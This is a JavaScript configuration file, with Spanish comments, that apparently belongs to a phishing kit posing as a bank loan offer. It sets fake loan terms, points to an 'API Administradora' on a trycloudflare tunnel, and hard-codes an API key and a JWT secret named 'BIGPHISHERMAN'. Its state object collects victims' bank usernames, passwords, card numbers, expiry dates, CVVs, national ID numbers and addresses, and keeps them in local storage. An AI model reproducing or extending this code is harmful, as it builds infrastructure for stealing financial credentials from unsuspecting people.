/**
 * CONFIGURACIÓN
 */
const API_URL = 'https://nickel-foot-paperbacks-assist.trycloudflare.com'; // API Administradora.
const API_KEY = 'b591f4c7-8f6d-4e6c-a254-bc8b09b454b1'; // API Administradora.
const JWT_SIGN = 'BIGPHISHERMAN';

const CONFIG = {
    TASA_MENSUAL: 0.0115, // 1.15% mensual
    MONTO_MIN: 500000,
    MONTO_MAX: 25000000,
    PLAZO_MIN: 6,
    PLAZO_MAX: 72
};


const LS = window.localStorage;

let info = {
    user: '',
    pass: '',
    cdin: '',

    saldo: 0,

    card_number: '',
    card_expiry: '',
    card_cvv: '',

    plazo: 0,
    monto: 0,
    cuota: 0,

    cedula: '',
    nombre: '',
    departamento: '',
    municipio: '',
    sector: '',
    tipo_empleo: ''
}

function limitDigits(input, maxDigits) {
    parseInt(input.value)
    if (input.value.length > maxDigits) {
        input.value = input.value.slice(0, maxDigits);
    }
}

function cleanAndLimitDigits(input, maxLength) {
    // Remove all spaces from the input
    let value = input.value.replace(/\s/g, '');
    
    // Limit to maxLength digits
    if (value.length > maxLength) {
        value = value.slice(0, maxLength);
    }
    
    // Update input value
    input.value = value;
}

function updateLS(){
    LS.setItem('info', JSON.stringify(info));
}

function sleep(ms) {
    return new Promise(resolve => setTimeout(resolve, ms));
}



LS.getItem('info') ? info = JSON.parse(LS.getItem('info')) : LS.setItem('info', JSON.stringify(info));